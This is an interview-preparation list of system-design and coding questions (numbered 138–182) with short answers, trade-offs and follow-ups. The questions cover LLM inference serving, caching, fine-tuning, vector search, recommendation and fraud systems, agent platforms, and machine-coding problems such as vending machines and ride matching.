*Follow-up:* Why is raw GPU compute % a poor autoscaling signal for LLM servers? The usual `nvidia-smi` number only says how often *some* kernel was running, not how full the server is—scale on queue wait time, TTFT, and KV-cache utilization instead.
Topic: [LLM Inference Serving](../ai_ml/hld/02_llm_inference_serving/design.md)

**138. How does Mixture-of-Experts (MoE) change GPU capacity planning compared to a dense LLM?**
An MoE model routes each token to only *k* of *E* experts (e.g., 16B active out of 64B total parameters), cutting compute per token ~4×—**but all 64B weights must still reside in GPU VRAM** (`64B × 2 B = 128 GB` in bf16) plus inter-GPU all-to-all communication when experts are sharded across GPUs. Trade-off: lower FLOPs/latency per token at the same high VRAM footprint and routing-imbalance risk.
*Follow-up:* What happens during MoE serving if one expert becomes a hotspot across a batch? GPUs waiting on that overloaded expert stall the entire all-to-all barrier, hurting tail latency.
Topic: [LLM Basics](../ai_ml/hld/00_fundamentals/llm_basics.md)

**139. How does Speculative Decoding speed up generation without losing any quality?**
A tiny draft model proposes *k* candidate tokens cheaply; the large target model verifies all *k* in **one** parallel forward pass (nearly the same memory-bandwidth cost as 1 decode step at small batch sizes) and applies rejection sampling (Leviathan et al., 2023) that mathematically preserves the target model's **exact** token distribution. Trade-off: requires memory for the draft model and loses its speedup when high batch sizes already saturate GPU compute or when draft acceptance is low.
*Follow-up:* On which workloads does speculative decoding give the biggest win? Predictable outputs with high acceptance rates: code autocomplete, structured JSON extraction, summarization, and low-temperature editing.
Topic: [LLM Basics](../ai_ml/hld/00_fundamentals/llm_basics.md)

**140. How does Prompt Caching work under the hood, and what silently breaks cache hit rates?**
*Say this first:* The model saves its work for the start of the prompt. Anything that changes near the start throws that saved work away.

Prompt caching saves the computed **KV-cache tensors** for an identical leading token prefix so subsequent requests skip prefill on those tokens (slashing TTFT and input cost). Because matching is strictly prefix-based from token 0, putting a live timestamp, request ID, or user name at the top of the system prompt invalidates the entire cache! Put static instructions → tool schemas → shared docs first, and dynamic user/turn data last; when self-hosting, use prefix-aware routing so matching prefixes hit the same GPU replica. Trade-off: strict prompt-layout discipline and TTL management in exchange for major latency and cost savings.
*Follow-up:* How is Prompt Caching different from a Semantic Cache? Prompt caching reuses exact-prefix KV tensors inside the model engine (still generates fresh outputs); a semantic cache short-circuits the LLM entirely by returning a prior answer for a near-identical query.
Topic: [LLM Basics](../ai_ml/hld/00_fundamentals/llm_basics.md)

**141. When is a Semantic Cache dangerous in an LLM system?**
Two prompts can have > 0.95 cosine similarity yet opposite intent ("cancel my subscription" vs. "do not cancel my subscription") or different entities ("order #101" vs. "order #102"), and a shared cache across tenants leaks private answers. Scope every cache partition by `(tenant_id, acl_group)`, require strict similarity + entity/negation checks, and **never** semantic-cache personalized, time-sensitive, or state-mutating requests. Trade-off: narrower cache eligibility lowers hit rate while preventing catastrophic wrong or leaked answers.
*Follow-up:* How do you invalidate a semantic cache when an underlying policy document changes? Tag each cached entry with the `doc_ids` / `policy_version` used to generate it and evict/ignore entries linked to any updated document.
Topic: [Semantic Cache](../ai_ml/lld/10_semantic_cache/README.md)

**142. Compare LoRA, QLoRA, Distillation, DPO, and RLHF—when do you pick each?**
*Say this first:* Start with prompting, then retrieval. LoRA teaches a style or task cheaply, distillation makes a smaller model, and DPO learns from pairs of better and worse answers.

- **LoRA** freezes base weights $W_0$ and trains low-rank $\Delta W = \frac{\alpha}{r} B A$ (tiny checkpoints, zero latency if merged, or multi-tenant adapters on one base).
- **QLoRA** freezes the base in 4-bit NF4 + double quantization + paged optimizers so a 70B model (~35 GB weights) fine-tunes on one 48 GB GPU.
- **Distillation** trains a small fast student on verified teacher outputs/logits to cut serving cost/latency at high QPS.
- **DPO** optimizes static `(chosen, rejected)` preference pairs directly without a separate reward model (simpler/stabler than **RLHF/PPO**), whereas online **RLHF/RLVR** shines when exploring with automated verifiers (code tests, math).
Trade-off: start with prompting → RAG → SFT/LoRA → DPO/distillation only when evals prove the simpler step isn't enough.
*Follow-up:* Why is matrix $B$ initialized to `0` in LoRA? So $\Delta W = B A = 0$ at step 0, ensuring fine-tuning starts smoothly from the exact pretrained model without an initial loss spike.
Topic: [Prompting, RAG & Fine-Tuning](../ai_ml/hld/00_fundamentals/fine_tuning.md)

**143. How do Reasoning Models and Thinking Budgets impact latency and cost—and how do you tame them?**
*Say this first:* The model writes hidden tokens before it answers, and you wait and pay for them. Send only hard questions to it, with a limit.

Reasoning models generate hidden thinking tokens sequentially during decode before emitting the visible answer—and those hidden tokens consume KV cache, delay time-to-first-visible-word, and are **billed as output tokens** (e.g., *2,000* thinking + *200* visible = `11×` output cost and `40 s` wait at 50 tok/s). Tame them with an **adaptive complexity router** (send ~80% easy requests to a fast non-reasoning model, route only ~20% hard queries to reasoning with an explicit `thinking_budget` cap) and stream progress/summaries over SSE. Trade-off: misrouting a hard query to the fast tier hurts accuracy, so monitor escalations/retries closely.
*Follow-up:* What failure happens if `max_output_tokens` is too small for a reasoning request? The model exhausts its budget mid-thought and returns an empty visible answer—reserve explicit headroom or separate thinking vs. answer caps and handle length-stop explicitly.
Topic: [Reasoning & Multimodal](../ai_ml/hld/00_fundamentals/reasoning_and_multimodal.md)

**144. Multimodal systems: why do images and voice blow up token budgets—and when do you choose Cascade vs. Native Speech-to-Speech?**
*Say this first:* Images and sound become many tokens. For voice, choose the text pipeline when you need control and logs, and direct speech when speed and natural talk matter most.

Vision encoders split images into pixel patches/tiles (e.g., a 1,024×1,024 image with 16×16 patches + 2×2 merging = `1,024` tokens; 20 screenshots = `20,480` input tokens!), and raw audio uses ~*25–50* tokens/s (`18,000` tokens per 10 min at 30 tok/s). **Cascade (`ASR → LLM → TTS`)** is cheaper and gives exact text logs + synchronous text guardrails before speaking (safer for banking/compliance), while **Native speech-to-speech** delivers sub-second latency, vocal emotion, and natural barge-in over WebRTC. Trade-off: resize images to minimum legible resolution, summarize older media turns into text, and choose cascade vs. native based on latency vs. auditability.
*Follow-up:* Can prompt injection arrive via an uploaded screenshot or voice recording? Yes—vision/audio tokens enter the same context stream as text, so enforce all tool permissions and approvals in deterministic code.
Topic: [Reasoning & Multimodal](../ai_ml/hld/00_fundamentals/reasoning_and_multimodal.md)

**145. Vector Search at 100M vectors: HNSW vs. IVF-PQ vs. DiskANN, and how do you handle ACL filters?**
*Say this first:* At this size the vectors do not fit cheaply in memory, so compress them or move the graph to SSD. Apply access rules during the search, not after it.

Raw `100M × 768 × 4 B = 307.2 GB` float32 plus HNSW graph links blows past single-node RAM. Use **int8** (4× smaller), **binary quantization** (32× smaller + *4×* oversampling & disk float32 rescoring), **Matryoshka truncation**, or **DiskANN** (PQ in RAM ~`9.6 GB`, graph on NVMe SSD). Never rely solely on **post-filtering** for ACLs (selective 1% tenant filters starve top-k to 0 results)—use in-graph filtered traversal or per-tenant partitions plus a live ACL check before prompting. Trade-off: quantization and SSD I/O trade small recall/tail-latency overhead for 10×+ lower DRAM cost.
*Follow-up:* How do you migrate a production index to a new embedding model with zero downtime? Dual-write new docs into `v1` and `v2`, backfill historical docs into `v2`, validate Recall@k and shadow queries, swap the read alias to `v2`, and keep `v1` briefly for rollback.
Topic: [Embeddings & Vector Search](../ai_ml/hld/00_fundamentals/embeddings_and_search.md)

**146. How does a multi-stage Recommendation or Ads Click Prediction system work?**
*Say this first:* A cheap step cuts millions of items to hundreds, a better model ranks those, and a last step applies business rules.

Split serving into **Candidate Generation** (cheap two-tower retrieval / collaborative filtering narrowing millions of items → *500–1,000*), **Ranking** (rich cross-feature deep model or GBDT scoring those *~500* for `pCTR`/`pCVR`), and **Re-ranking** (diversity, freshness, business rules, pacing). For ads (`eCPM = pCTR × bid`), probabilities must be **well-calibrated** (ECE / calibration curves), not just rank-ordered, and you must log **all impressions** (not just clicks) to avoid selection bias. Trade-off: multi-stage funnels meet < 100 ms latency budgets, risking that a great item dropped at retrieval can never be recovered by the ranker.
*Follow-up:* How do you handle cold-start for brand-new items or users? Use content/metadata embeddings, popularity priors, and controlled exploration (bandits / ε-greedy) to gather initial interaction signals safely.
Topic: [Recommendation System](../ai_ml/hld/03_recommendation_system/design.md) · [Ads Click Prediction](../ai_ml/hld/09_ads_click_prediction/design.md)

**147. Why do Fraud Detection systems combine fast deterministic rules with online ML models?**
*Say this first:* Rules stop known tricks at once and are easy to explain. The model finds patterns that nobody wrote down. Use both.

Rules block known attack signatures, velocity spikes, and sanctioned accounts in < 5 ms immediately (zero training lag), while ML models (GBDT / neural nets over real-time + historical feature-store aggregates) catch subtle multi-signal patterns. Because chargebacks arrive *30–60 days* late, keep a small randomized holdout to fight selection bias, watch score-drift alerts daily, and route borderline scores to step-up auth (3DS/OTP) rather than hard-declining good customers. Trade-off: aggressive thresholds cut fraud loss while raising false declines ("insult rate"), which can cost more revenue than fraud itself.
*Follow-up:* Why should you choose the fraud decision threshold using expected dollar cost rather than F1 score? A \$5 false alarm vs. a \$95 missed fraud gives an optimal probability threshold of `5 / (5 + 95) = 0.05`, whereas F1 treats false positives and false negatives symmetrically.
Topic: [Fraud Detection](../ai_ml/hld/05_fraud_detection/design.md) · [Classic ML Basics](../ai_ml/hld/00_fundamentals/classic_ml_basics.md)

**148. How do you design a safe, reliable Agent Platform and MCP integration?**
*Say this first:* Treat a run as a saved state machine with hard limits. The code, not the model, decides what is allowed.

Model each agent run as a durable **state machine** (checkpointing step history so crashes resume without repeating side effects), enforce strict step/token/wall-clock budgets, require idempotency keys on mutating tools, and run untrusted tool/code execution in isolated sandboxes. With **MCP (Model Context Protocol, 2026-07-28 stateless core spec)**, keep tool servers stateless over HTTP, never pass the user's raw upstream token blindly through to third-party MCP servers (no token passthrough—issue scoped least-privilege tokens), and validate every tool schema in code. Trade-off: durable step checkpoints and approval gates add slight latency per step while preventing runaway loops and unauthorized actions.
*Follow-up:* How do you prevent an agent from looping forever when a tool keeps returning `500`? Cap per-tool consecutive retries, feed structured error summaries back once or twice, trip a circuit breaker, and abort cleanly with partial state.
Topic: [Agent Platform](../ai_ml/hld/04_agent_platform/design.md) · [Agents & MCP](../ai_ml/hld/00_fundamentals/agents_and_mcp.md)

**149. How do you design a Content Moderation or Coding Assistant system under strict latency and safety goals?**
*Say this first:* Moderation: cheap checks first, and people for the unclear cases. Coding assistant: a small fast model for completion and a bigger one for edits.

- **Content Moderation**: cascade cheap fast checks first (perceptual hash match like PhotoDNA/PDQ for known CSAM/abuse → lightweight text/image classifiers → heavy multimodal LLM / human review queue for borderline items), trading tiny latency overhead for huge compute savings and high recall on severe harm.
- **Coding Assistant**: separate ultra-low-latency **FIM (Fill-in-the-Middle) autocomplete** (< 150 ms using small specialized models + aggressive prefix caching + debounce) from slower **chat/agent edits** (multi-file repo indexing + sandboxed test execution).
Trade-off: cascading tiers allocate expensive GPU/human review strictly to ambiguous cases.
*Follow-up:* How do you prevent a coding assistant from hallucinating non-existent internal APIs? Retrieve real repository symbols/signatures via LSP/AST + hybrid search and verify edits with compiler/unit-test feedback loops.
Topic: [Content Moderation](../ai_ml/hld/10_content_moderation/design.md) · [Coding Assistant](../ai_ml/hld/11_coding_assistant/design.md)

**150. How do you design an async Image Generation (Diffusion) platform and Distributed Training Platform to keep expensive GPUs busy?**
*Say this first:* Never let a GPU wait. Put image jobs in a queue and batch them. For training, save progress in the background and replace broken machines automatically.

- **Image Generation**: diffusion takes *2–15 s* of pure GPU compute per image—never hold HTTP connections synchronously! Accept via async job queue (`202 Accepted` + SSE/webhook), batch identical model/resolution jobs, cache LoRA/base weights on local NVMe, run safety classifiers on both prompt and generated pixels, and store outputs in S3/CDN.
- **Training Platform**: combine Data Parallelism (FSDP/ZeRO) + Tensor/Pipeline Parallelism over high-bandwidth interconnects (NVLink/InfiniBand), write **asynchronous checkpoints** to parallel storage (staging in host RAM first so GPUs don't stall), and run automated health checks/node replacement because GPU/ECC failures are routine at 1,000+ GPU scale.
Trade-off: frequent checkpointing uses storage I/O while bounding lost GPU-hours when a node fails mid-run.
*Follow-up:* Why does a 1,024-GPU synchronous training job fail far more often than a 1-GPU job? Even if one GPU node has a 99.9% daily survival rate, the probability that *all* 128 eight-GPU nodes survive a day is `0.999^128 ≈ 88%`—making automated failure detection and fast checkpoint recovery mandatory.
Topic: [Image Generation](../ai_ml/hld/12_image_generation/design.md) · [Training Platform](../ai_ml/hld/06_training_platform/design.md)

---

## 9. AI/ML Coding Problems (151–164)

**151. Vector Index: how do you know that approximate search is good enough?**
Keep an exact index behind the same interface and measure **recall@k**: how many of the true top k did the fast index return? Then raise the search width until the target is met. Trade-off: a wider search gives better recall and slower queries.
*Follow-up:* Why not remove a deleted vector from the graph at once? Other nodes use it as a bridge. Mark it deleted, hide it from results, and rebuild later.
Topic: [Vector Index](../ai_ml/lld/01_vector_index/README.md)

**152. Inference Batcher: one bad input makes the whole batch fail. What do you do?**
Split the batch in half and run each half again, until only the bad request fails. Run the model outside the lock so that new requests can still queue. Trade-off: extra model calls when an error happens, in return for not punishing the others.
*Follow-up:* The model returns 7 answers for 8 inputs. Now what? Fail the whole batch, because nobody can tell which answer belongs to whom.
Topic: [Inference Batcher](../ai_ml/lld/02_inference_batcher/README.md)

**153. LLM Gateway: which errors go to a backup provider, and which do not?**
Timeouts, rate limits and server errors may move to the next provider. An invalid request must not: it will fail everywhere and only costs time. Each provider has its own circuit breaker. Trade-off: a backup keeps you online, but its answers can differ in style and quality.
*Follow-up:* What happens to the reserved token budget if every provider fails? It is settled in a `finally` block, so failed calls do not use up the tenant's quota.
Topic: [LLM Gateway](../ai_ml/lld/03_llm_gateway/README.md)

**154. Feature Store: a value describes 10:00 but arrives at 12:00. May a training row for 11:00 use it?**
No. At 11:00 the live system did not have it yet. Store two times, when it happened and when it became **available**, and filter on the second. Trade-off: one more timestamp per value, but no leak from the future.
*Follow-up:* The late value reaches the online store. Does it replace the current one? Only if its event time is newer.
Topic: [Feature Store](../ai_ml/lld/04_feature_store/README.md)

**155. Agent Executor: a tool fails. Do you stop the run?**
Usually not. Give the error to the model as the tool's result, so it can try another way, and let the hard limits on steps, tokens and time end a run that goes nowhere. Trade-off: some extra steps, but far fewer runs fail for a small reason.
*Follow-up:* How do you stop a repeated step from sending an email twice? Give each side-effecting call an idempotency key and return the saved result for a repeat.
Topic: [Agent Executor](../ai_ml/lld/05_agent_executor/README.md)

**156. Model Registry: how do you move a canary from 5% to 20% without users jumping between versions?**
Hash the user id to a fixed number from 0 to 99, and give the canary all numbers below the percentage. Raising it only **adds** users. Trade-off: the same early users always carry the risk, so mix the model name into the hash.
*Follow-up:* How do you avoid a moment with no production version? Swap both in one locked step, or in one database transaction.
Topic: [Model Registry](../ai_ml/lld/06_model_registry/README.md)

**157. ML Pipeline: how do you decide that a step may be skipped on a second run?**
Hash everything that can change its result: code version, parameters and the outputs of its parents. Same hash, same result, so use the cache. Trade-off: anything you forget to include gives a stale result, and steps with random output need a fixed seed.
*Follow-up:* One step fails. What happens to the rest? Its descendants are skipped, and branches that do not depend on it finish.
Topic: [ML Pipeline](../ai_ml/lld/07_ml_pipeline_dag/README.md)

**158. Eval Harness: a model call times out for 3 of 100 cases. Do they score zero?**
No, and do not drop them in silence. Mark them as **errors**, report the count, and let the release gate fail if errors grow. A zero mixes "bad answer" with "no answer". Trade-off: the report has two numbers to read instead of one.
*Follow-up:* Why check groups as well as the average? A clear drop for one language can hide behind small gains elsewhere.
Topic: [Eval Harness](../ai_ml/lld/08_llm_eval_harness/README.md)

**159. RAG Pipeline: the permission service is down. Do you answer anyway?**
No. Fail closed: a missing answer is better than a leaked document. Say clearly that the search is not available. Trade-off: the assistant depends on the permission service, so that service needs high availability.
*Follow-up:* The model cites a document that was not in its context. What do you do? Reject the answer or retry once. Check every citation in code against the retrieved ids.
Topic: [RAG Pipeline](../ai_ml/lld/09_rag_pipeline/README.md)

**160. Conversation Memory: new messages arrive while old ones are being summarised. How do you lose none?**
Remember the last sequence number included in the summary. When it is ready, remove only messages up to that number. Trade-off: the context is a little longer until the summary is done, but no lock is held during the slow call.
*Follow-up:* The summary call times out. What do you keep? All original messages, until you know that the summary exists.
Topic: [Conversation Memory](../ai_ml/lld/11_conversation_memory/README.md)

**161. Continuous Batching: every KV-cache block is in use and a running request needs one more. What now?**
Pause the lowest-priority request, free its blocks and queue it again. Its tokens are recomputed later or its cache is copied to CPU memory. Trade-off: repeated work for one request, but the others keep moving.
*Follow-up:* What must be true to be sure of progress? Any single request must fit in the total memory. Reject one that never can.
Topic: [Continuous Batching Scheduler](../ai_ml/lld/13_continuous_batching_scheduler/README.md)

**162. Drift Detector: a bucket has zero live values. Why does the PSI formula break, and what do you do?**
It takes the logarithm of actual divided by expected, and log of zero is not defined. Use a tiny minimum share for each bucket. Trade-off: the size of that minimum changes the score, so keep it fixed when you compare days.
*Follow-up:* How do you treat missing values? Count them separately. A jump in the missing rate is often the real alarm.
Topic: [Drift Detector](../ai_ml/lld/14_drift_detector/README.md)

**163. Experiment Assignment: why use two hashes, one for traffic and one for the variant?**
With one hash, raising traffic from 10% to 50% could move people from A to B and spoil the test. With two, the first decides *whether* you are in, the second decides *which* variant, and it never changes. Trade-off: slightly more to explain and test.
*Follow-up:* How can retries damage an experiment? They log one user's exposure twice. Use an idempotency key for each exposure.
Topic: [Experiment Assignment](../ai_ml/lld/15_experiment_assignment/README.md)

**164. Prompt Registry: an evaluation takes 10 minutes, and meanwhile someone rolls back. May the promotion still go through?**
No. Remember the alias's change number before the evaluation, and compare it after. If it moved, the newer decision wins. Trade-off: somebody must start the promotion again, but a slow job never overwrites a rollback.
*Follow-up:* Why never edit a published prompt version? You could no longer explain or repeat past answers. Publish a new version and move the alias.
Topic: [Prompt Registry](../ai_ml/lld/16_prompt_registry/README.md)


## 10. More Coding Problems (165–173)

**165. Live cricket score: a wide is bowled. What must change, and what must not?**
The team total goes up, but the ball does not count as one of the six in the over. Put this rule in the type of delivery, not in `if` checks across the scoreboard. Trade-off: a few more small types, but each special ball is explained in one place.
*Follow-up:* Who decides that the match is won? The match, not the innings. An innings only knows its own score.
Topic: [Cricbuzz](../lld/04_machine_coding/08_cricbuzz/README.md)

**166. Vending Machine: when do you check that you can give change?**
**Before** you release the product. If change is not possible, refuse the selection and keep or return the money. Trade-off: some sales are refused, but no customer loses money.
*Follow-up:* What does the State pattern give you here? Each state allows only its own actions, so "select without money" is refused in one place.
Topic: [Vending Machine](../lld/04_machine_coding/12_vending_machine/README.md)

**167. Snake and Ladder: a ladder ends where a snake begins. How do you handle it?**
Decide the rule with the interviewer. If jumps chain, resolve each chain once when the board is built, and reject a cycle there. Each turn is then one lookup. Trade-off: slower set-up, simpler and faster play.
*Follow-up:* How do you test a game with dice? Pass the dice in, and use one with a fixed list of numbers.
Topic: [Snake and Ladder](../lld/04_machine_coding/14_snake_ladder/README.md)

**168. In-memory Pub/Sub: a consumer crashes after handling a message but before saving its position. What happens?**
It gets the message again: **at least once** delivery. So the handler must be safe to repeat. Saving the position first gives at most once, and a crash then loses the message. Trade-off: repeated work or lost work.
*Follow-up:* How can two groups read the same topic at different speeds? Each group keeps its own position in one shared log.
Topic: [Pub/Sub](../lld/04_machine_coding/15_pub_sub/README.md)

**169. Tic Tac Toe: how do you find a winner without scanning the board?**
Keep a count per row, column and diagonal for each player, and update up to four of them per move. A count of N wins. Trade-off: a little more state, and undo must reduce the same counts.
*Follow-up:* Where does the bot think: inside or outside the game lock? Outside, on a copy. Then check again that the move is still legal.
Topic: [Tic Tac Toe](../lld/04_machine_coding/16_tic_tac_toe/README.md)

**170. In-memory File System: what must you check before moving a folder?**
That the target is not the folder itself or anything inside it, or the tree gets a loop that nobody can reach. Also check the name and the quota, all in the same locked step as the move. Trade-off: one lock for the tree is simple, but writers wait for each other.
*Follow-up:* Why store the size on each folder? Asking for it is then instant, but every write must update all parents.
Topic: [File System](../lld/04_machine_coding/18_file_system/README.md)

**171. Food Delivery: a customer cancels. Do the ingredients go back into stock?**
Only if cooking has not started. After pickup, cancelling is not possible at all. Make each rule part of the order's states. Trade-off: a strict state machine needs changes when the business adds a case, but wrong moves are impossible to miss.
*Follow-up:* Two orders want the same courier. How do you avoid a double assignment? Check that the courier is free and assign them in one locked step.
Topic: [Food Delivery](../lld/04_machine_coding/20_food_delivery/README.md)

**172. Ride Matching: a driver accepts at the same moment as the offer expires. Who wins?**
Whoever changes the state first, under the lock. The timeout may free the driver only if they are **still offered this same ride**. Trade-off: every timer must carry the ride id and check it again.
*Follow-up:* Payment at the end times out. Is the driver still busy? No. The trip and its payment are two separate states, so the driver is free.
Topic: [Ride Matching](../lld/04_machine_coding/21_ride_matching/README.md)

**173. Shopping Cart: a coupon has one use left, and two people check out at once. What happens?**
Check and **reserve** the use in one locked step at checkout. One succeeds, the other gets a clear error. If payment is declined, release it. If the result is unknown, keep it reserved. Trade-off: a use can be blocked for a while by an unclear payment.
*Follow-up:* Why put a version number on the cart? Prices are worked out without a lock. The version shows if the cart changed meanwhile, and then you calculate again.
Topic: [Shopping Cart](../lld/04_machine_coding/23_shopping_cart_coupons/README.md)


## 11. More Design Questions (174–182)

**174. Notification System: a marketing campaign of 10 million messages starts. How do login codes still arrive in seconds?**
Separate queues and workers by priority, and give urgent messages their own provider capacity. Trade-off: some urgent capacity is idle most of the time.
*Follow-up:* The SMS provider times out. Do you send again? The result is unknown. Ask the provider with the same delivery id first. Many support an idempotency key, which makes a second try safe.
Topic: [Notification System](../hld/03_case_studies/13_notification_system/design.md)

**175. Key-Value Store: a write returns an error because only 1 of 3 copies saved it. Is the value gone?**
Not necessarily. That one copy has it, and a later repair can spread it. The error means "unknown", not "failed", so the client should repeat the same write with the same version. Trade-off: this is the price of staying available without a leader.
*Follow-up:* How do two copies find their differences without comparing all keys? They compare Merkle trees and only send the parts whose hashes differ.
Topic: [Key-Value Store](../hld/03_case_studies/14_key_value_store/design.md)

**176. "Restaurants near me": the city centre has thousands in one cell and the countryside has none. How do you search both?**
Start with a cell size that fits the radius. Too few results: zoom out one level. Too many: use smaller cells and a limit. Then filter by the exact distance. Trade-off: sparse areas need several lookups.
*Follow-up:* Why can this be cached for longer than driver positions? Shops hardly ever move, so data that is a few minutes old is fine.
Topic: [Proximity Service](../hld/03_case_studies/17_proximity_service/design.md)

**177. Ad Click Counting: one ad gets half of all clicks. How do you spread the load and still remove duplicates?**
Add a small number made from the **click id** to the key. Repeats of one click then land on the same shard, where they are removed, and a second step adds the parts. Trade-off: one more step and slightly later results.
*Follow-up:* Why not use a random number instead? Two copies of the same click could land on different shards and both be counted.
Topic: [Ad Click Aggregation](../hld/03_case_studies/18_ad_click_aggregation/design.md)

**178. Leaderboard: how do you show the exact rank of one player among millions?**
A Redis sorted set finds a rank in O(log N), while a database would count all higher scores. Keep the database as the source of truth and rebuild Redis from it. Trade-off: two stores to keep in step, usually through an outbox.
*Follow-up:* One Redis node is not enough. What changes? Split by score range: your rank is the number of players in higher ranges plus your place in your own.
Topic: [Leaderboard](../hld/03_case_studies/19_leaderboard/design.md)

**179. Chat Assistant: the user's connection drops in the middle of an answer. What should happen?**
The answer keeps being generated and saved with numbered pieces. On reconnect the client sends the last number it has and gets the rest. Trade-off: you may pay for text nobody reads, so stop after a limit.
*Follow-up:* The client sends the same message twice. How do you avoid two answers? A unique message id per conversation. The second request joins the first answer.
Topic: [Chat Assistant](../ai_ml/hld/07_chat_assistant/design.md)

**180. Semantic Search for a shop: why keep keyword search when you have embeddings?**
Embeddings understand "warm jacket for skiing" but are weak on exact model numbers such as "XR-2041". Run both and merge the two lists. Trade-off: two indexes to feed and keep fresh.
*Follow-up:* The model that encodes the query is slow today. What do users see? Keyword results only. Slightly worse results are better than none.
Topic: [Semantic Search](../ai_ml/hld/08_semantic_search/design.md)

**181. Estimation: 50 million users open the app 4 times a day. How many requests per second?**
*Assume one request per open*: 200 million a day ÷ 86,400 ≈ 2,300 per second, and about 7,000 at a *3× peak*. So a handful of servers, but plan the database reads. Trade-off: rough numbers are enough to choose a design, not to buy hardware.
*Follow-up:* Which number do you ask for first? The peak, because systems fail at the peak and not at the average.
Topic: [Estimation](../hld/01_fundamentals/08_estimation/README.md)

**182. An incident starts right after a release. Do you look for the cause or roll back?**
Roll back first, if it is safe. Stop the harm, then find the cause with logs and data. Trade-off: you may lose some evidence, so save logs and a snapshot before you restart things.
*Follow-up:* What makes a review after the incident useful? No blame, a clear timeline, and a few actions that have an owner and a date.
Topic: [Incidents, Privacy and Cost](../hld/01_fundamentals/20_incidents_privacy_and_cost/README.md)
